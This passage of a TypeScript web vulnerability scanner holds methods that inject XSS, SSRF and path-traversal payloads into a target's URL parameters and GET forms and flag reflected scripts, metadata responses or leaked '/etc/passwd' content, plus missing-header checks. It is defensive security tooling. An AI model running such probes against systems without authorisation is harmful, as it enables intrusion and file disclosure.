    const findings: VulnerabilityFinding[] = [];
    
    if (!this.config.enableXss) return findings;

    try {
      const parsedUrl = new URL(url);
      const originalValue = parsedUrl.searchParams.get(param) || '';

      for (const { payload, type, severity } of XSS_PAYLOADS) {
        if (this.isCancelled) break;

        parsedUrl.searchParams.set(param, payload);
        const testUrl = parsedUrl.toString();

        const response = await this.httpClient.get(testUrl);

        // Check if payload is reflected in response without proper encoding
        const encodedPayload = encodeURIComponent(payload);
        const decodedPayload = decodeURIComponent(payload);
        
        // Look for unescaped reflection of our payload
        if (
          response.body.includes(payload.replace('<script>', '&lt;script&gt;').substring(0, 20)) ||
          response.body.includes(decodedPayload.substring(0, 20))
        ) {
          // Verify it's actually executable (not inside quotes or properly escaped)
          const escapedPayload = payload.substring(0, 15).replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
          const contextPatterns = [
            new RegExp(payload.replace(/[.*+?^${}()|[\]\\]/g, '\\$&').substring(0, 30), 'i'),
            new RegExp('>[^<]*' + escapedPayload, 'i'),
          ];

          let isExecutable = false;
          for (const pattern of contextPatterns) {
            if (pattern.test(response.body)) {
              isExecutable = true;
              break;
            }
          }

          // Also check for event handlers that survived
          for (const xssPattern of XSS_INDICATORS) {
            if (xssPattern.test(response.body)) {
              isExecutable = true;
              break;
            }
          }

          if (isExecutable) {
            findings.push({
              id: this.generateId(),
              type: `xss_${type}`,
              severity,
              title: `${type.charAt(0).toUpperCase() + type.slice(1)} XSS in '${param}'`,
              description: `Cross-Site Scripting (XSS) vulnerability detected. User-supplied input is being reflected in the response without proper output encoding.`,
              url,
              parameter: param,
              httpMethod: 'GET',
              payload,
              evidence: this.extractEvidence(response.body, payload),
              requestDetails: { url: testUrl, method: 'GET', headers: {} },
              responseSnippet: response.body.substring(0, 800),
              confidence: 0.85,
              cvssScore: severity === 'high' ? 7.5 : 6.1,
              cweId: 'CWE-79',
              owaspCategory: 'A03:2021-Injection',
              remediation: 'Implement Context-Aware Output Encoding. Use Content-Security-Policy headers. Validate and sanitize user input.',
              references: ['https://owasp.org/www-community/attacks/xss/', 'https://cheatsheetseries.owasp.org/cheatsheets/Cross_Scripting_Prevention_Cheat_Sheet.html'],
              verified: false,
              falsePositiveRisk: 'medium',
              timestamp: new Date(),
            });
          }
        }

        if (this.config.delay > 0) {
          await new Promise(r => setTimeout(r, this.config.delay));
        }
      }

      parsedUrl.searchParams.set(param, originalValue);

    } catch (error) {
      this.emit('scan-error', { url, param, error, phase: 'xss' });
    }

    return findings;
  }

  /**
   * Test for Server-Side Request Forgery (SSRF)
   */
  private async testSsrf(url: string, param: string): Promise<VulnerabilityFinding[]> {
    const findings: VulnerabilityFinding[] = [];
    
    if (!this.config.enableSsrf) return findings;

    try {
      const parsedUrl = new URL(url);
      const originalValue = parsedUrl.searchParams.get(param) || '';

      for (const { payload, indicator, severity } of SSRF_PAYLOADS) {
        if (this.isCancelled) break;

        parsedUrl.searchParams.set(param, payload);
        const testUrl = parsedUrl.toString();

        const response = await this.httpClient.get(testUrl);

        // Check for indicators of successful SSRF
        if (
          response.body.toLowerCase().includes(indicator.toLowerCase()) ||
          response.headers.location?.includes(indicator) ||
          (indicator === 'meta-data' && (response.status === 200 || response.status === 403 || response.status === 404))
        ) {
          findings.push({
            id: this.generateId(),
            type: 'ssrf',
            severity,
            title: `Server-Side Request Forgery (SSRF) in '${param}'`,
            description: 'Server-Side Request Forgery vulnerability detected. The application can be manipulated into making requests to internal services or cloud metadata endpoints.',
            url,
            parameter: param,
            httpMethod: 'GET',
            payload,
            evidence: this.extractEvidence(response.body, indicator),
            requestDetails: { url: testUrl, method: 'GET', headers: {} },
            responseSnippet: response.body.substring(0, 500),
            confidence: indicator.includes('metadata') ? 0.95 : 0.8,
            cvssScore: severity === 'critical' ? 9.2 : 7.5,
            cweId: 'CWE-918',
            owaspCategory: 'A10:2021-Server-Side Request Forgery',
            remediation: 'Validate and sanitize all user-supplied URLs. Use allowlists for permitted domains/IPs. Block requests to internal IP ranges.',
            references: ['https://portswigger.net/web-security/ssrf', 'https://cwe.mitre.org/data/definitions/918.html'],
            verified: indicator.includes('metadata'),
            falsePositiveRisk: indicator.includes('metadata') ? 'low' : 'medium',
            timestamp: new Date(),
          });
        }

        if (this.config.delay > 0) {
          await new Promise(r => setTimeout(r, this.config.delay));
        }
      }

      parsedUrl.searchParams.set(param, originalValue);

    } catch (error) {
      this.emit('scan-error', { url, param, error, phase: 'ssrf' });
    }

    return findings;
  }

  /**
   * Test for Path Traversal / Local File Inclusion
   */
  private async testPathTraversal(url: string, param: string): Promise<VulnerabilityFinding[]> {
    const findings: VulnerabilityFinding[] = [];
    
    if (!this.config.enablePathTraversal) return findings;

    try {
      const parsedUrl = new URL(url);
      const originalValue = parsedUrl.searchParams.get(param) || '';

      for (const { payload, indicator, severity } of PATH_TRAVERSAL_PAYLOADS) {
        if (this.isCancelled) break;

        parsedUrl.searchParams.set(param, payload);
        const testUrl = parsedUrl.toString();

        const response = await this.httpClient.get(testUrl);

        // Check for file content indicators
        if (
          response.body.includes(indicator) ||
          response.body.includes('root:x:0:0:') ||
          response.body.includes('[fonts]') ||
          response.body.includes('uid=') ||
          (indicator === 'base64' && response.body.match(/^[A-Za-z0-9+/]{20,}={0,2}$/))
        ) {
          findings.push({
            id: this.generateId(),
            type: indicator.includes('file') || payload.includes('/etc/') ? 'lfi' : 'path_traversal',
            severity,
            title: `${payload.includes('php://') ? 'PHP Wrapper ' : ''}${indicator.includes('root') ? 'Local File Inclusion (LFI)' : 'Path Traversal'} in '${param}'`,
            description: `File inclusion vulnerability detected. Application allows reading arbitrary files through path traversal or PHP wrapper exploitation.`,
            url,
            parameter: param,
            httpMethod: 'GET',
            payload,
            evidence: this.extractEvidence(response.body, indicator),
            requestDetails: { url: testUrl, method: 'GET', headers: {} },
            responseSnippet: response.body.substring(0, 600),
            confidence: response.body.includes('root:') ? 0.98 : 0.8,
            cvssScore: severity === 'critical' ? 7.5 : 5.5,
            cweId: payload.includes('php://') ? 'CWE-98' : 'CWE-22',
            owaspCategory: 'A01:2021-Broken Access Control',
            remediation: 'Do not use user input directly in file paths. Use a whitelist of permitted files. Sanitize path separators.',
            references: ['https://portswigger.net/web-security/file-path-traversal', 'https://cwe.mitre.org/data/definitions/22.html'],
            verified: response.body.includes('root:') || response.body.includes('uid='),
            falsePositiveRisk: response.body.includes('root:') ? 'low' : 'medium',
            timestamp: new Date(),
          });
        }

        if (this.config.delay > 0) {
          await new Promise(r => setTimeout(r, this.config.delay));
        }
      }

      parsedUrl.searchParams.set(param, originalValue);

    } catch (error) {
      this.emit('scan-error', { url, param, error, phase: 'path_traversal' });
    }

    return findings;
  }

  /**
   * Analyze missing security headers
   */
  private analyzeSecurityHeaders(url: string, headers: SecurityHeaders): VulnerabilityFinding[] {
    const findings: VulnerabilityFinding[] = [];
    
    if (!this.config.enableHeaderAnalysis) return findings;

    const headerFindings: Array<{ header: string; severity: Severity; cwe: string; desc: string }> = [
      { header: 'strict-transport-security', severity: 'medium', cwe: 'CWE-319', desc: 'HSTS header not set. This allows protocol downgrade attacks.' },
      { header: 'x-content-type-options', severity: 'low', cwe: 'CWE-16', desc: 'Missing X-Content-Type-Options header. MIME sniffing may be enabled.' },
      { header: 'x-frame-options', severity: 'medium', cwe: 'CWE-1021', desc: 'Missing X-Frame-Options header. Page can be embedded in iframes (clickjacking risk).' },
      { header: 'content-security-policy', severity: 'high', cwe: 'CWE-1021', desc: 'Missing Content-Security-Policy header. No protection against XSS and data injection attacks.' },
      { header: 'referrer-policy', severity: 'low', cwe: 'CWE-200', desc: 'Missing Referrer-Policy header. Full referrer may be leaked on navigation.' },
      { header: 'permissions-policy', severity: 'low', cwe: 'CWE-1021', desc: 'Missing Permissions-Policy header. Browser features cannot be restricted.' },
    ];

    for (const { header, severity, cwe, desc } of headerFindings) {
      if (!(headers as any)[header]) {
        findings.push({
          id: this.generateId(),
          type: 'missing_header',
          severity,
          title: `Missing Security Header: ${header}`,
          description: desc,
          url,
          httpMethod: 'GET',
          payload: '',
          evidence: `Header '${header}' not found in response`,
          requestDetails: { url, method: 'GET', headers: {} },
          responseSnippet: JSON.stringify(headers.raw),
          confidence: 1.0,
          cweId: cwe,
          owaspCategory: 'A05:2021-Security Misconfiguration',
          remediation: `Add the ${header} header to all responses. See OWASP secure headers reference.`,
          references: [`https://owasp.org/www-project/secure-headers/`],
          verified: true,
          falsePositiveRisk: 'none',
          timestamp: new Date(),
        });
      }
    }

    return findings;
  }

  /**
   * Extract evidence snippet around matched text
   */
  private extractEvidence(body: string, searchTerm: string, contextLength: number = 200): string {
    const index = body.toLowerCase().search(searchTerm.toLowerCase());
    if (index === -1) return body.substring(0, contextLength);
    
    const start = Math.max(0, index - contextLength / 2);
    const end = Math.min(body.length, index + searchTerm.length + contextLength / 2);
    
    return `...${body.substring(start, end)}...`;
  }

  // ==========================================================================
  // PUBLIC API METHODS
  // ==========================================================================

  /**
   * Run full web vulnerability scan
   */
  public async scan(targetUrl: string): Promise<{
    findings: VulnerabilityFinding[];
    crawlData: CrawlResult[];
    summary: {
      totalUrls: number;
      totalFindings: number;
      criticalCount: number;
      highCount: number;
      mediumCount: number;
      lowCount: number;
      infoCount: number;
    };
  }> {
    this.isRunning = true;
    this.isCancelled = false;
    this.findings = [];
    this.visitedUrls.clear();
    this.crawlResults.clear();

    this.emit('scan-start', { target: targetUrl, timestamp: new Date() });

    try {
      // Phase 1: Crawl the target
      this.emit('phase-change', { phase: 'crawling', message: 'Discovering pages and endpoints...' });
      await this.crawlRecursive(targetUrl);

      // Phase 2: Test discovered parameters
      this.emit('phase-change', { phase: 'scanning', message: 'Testing for vulnerabilities...' });
      
      for (const [url, crawlResult] of this.crawlResults) {
        if (this.isCancelled) break;

        // Test query parameters
        for (const param of crawlResult.parameters) {
          if (this.isCancelled) break;

          this.emit('testing-parameter', { url, param: param.name });

          // Run all enabled tests
          const [sqliFindings, xssFindings, ssrfFindings, ptFindings] = await Promise.all([
            this.testSqlInjection(url, param.name),
            this.testXss(url, param.name),
            this.testSsrf(url, param.name),
            this.testPathTraversal(url, param.name),
          ]);

          this.findings.push(...sqliFindings, ...xssFindings, ...ssrfFindings, ...ptFindings);
        }

        // Test form inputs
        for (const form of crawlResult.forms) {
          for (const field of form.fields) {
            if (this.isCancelled) break;

            // Build form URL with parameter
            const formUrl = form.method === 'GET' 
              ? `${form.action}?${field.name}=TEST`
              : form.action;

            // For POST forms, we'd need separate handling
            if (form.method === 'GET') {
              this.emit('testing-form', { url: formUrl, field: field.name });
              
              const [sqliFindings, xssFindings, ssrfFindings, ptFindings] = await Promise.all([
                this.testSqlInjection(formUrl, field.name),
                this.testXss(formUrl, field.name),
                this.testSsrf(formUrl, field.name),
                this.testPathTraversal(formUrl, field.name),
              ]);

              this.findings.push(...sqliFindings, ...xssFindings, ...ssrfFindings, ...ptFindings);
            }
          }
        }

        // Analyze security headers
        const headerFindings = this.analyzeSecurityHeaders(url, crawlResult.securityHeaders);
        this.findings.push(...headerFindings);

        if (this.config.delay > 0) {
          await new Promise(r => setTimeout(r, this.config.delay));
        }
      }

      // Compile results
      const crawlData = Array.from(this.crawlResults.values());
      const summary = this.compileSummary();

      this.isRunning = false;
      this.emit('scan-complete', { findings: this.findings, crawlData, summary });

      return { findings: this.findings, crawlData, summary };

    } catch (error) {
      this.isRunning = false;
      this.emit('scan-error', { error });
      throw error;
    }
  }

  /**
   * Compile scan summary statistics
   */
  private compileSummary() {
    const summary = {
      totalUrls: this.visitedUrls.size,
      totalFindings: this.findings.length,
      criticalCount: 0,
      highCount: 0,
      mediumCount: 0,
      lowCount: 0,
      infoCount: 0,
    };

    for (const finding of this.findings) {
      switch (finding.severity) {
        case 'critical': summary.criticalCount++; break;
        case 'high': summary.highCount++; break;
        case 'medium': summary.mediumCount++; break;
        case 'low': summary.lowCount++; break;
        case 'info': summary.infoCount++; break;
      }
    }

    return summary;
  }

  /**
   * Cancel running scan
   */
  public cancel(): void {
    this.isCancelled = true;
    this.emit('cancelled');
  }

  /**
   * Get scanner status
   */
  public getStatus(): {
    isRunning: boolean;
    isCancelled: boolean;
    urlsVisited: number;
    findingsCount: number;
    config: Required<WebScanConfig>;
  } {
    return {
      isRunning: this.isRunning,
      isCancelled: this.isCancelled,
      urlsVisited: this.visitedUrls.size,
      findingsCount: this.findings.length,
      config: this.config,
    };
  }

  /**
   * Cleanup resources
   */
  public destroy(): void {
    this.cancel();
    this.httpClient.destroy();
  }
}

// ============================================================================
// EXPORTS
// ============================================================================

export { NativeHttpClient, LightweightHtmlParser };
export default NativeWebScanner;
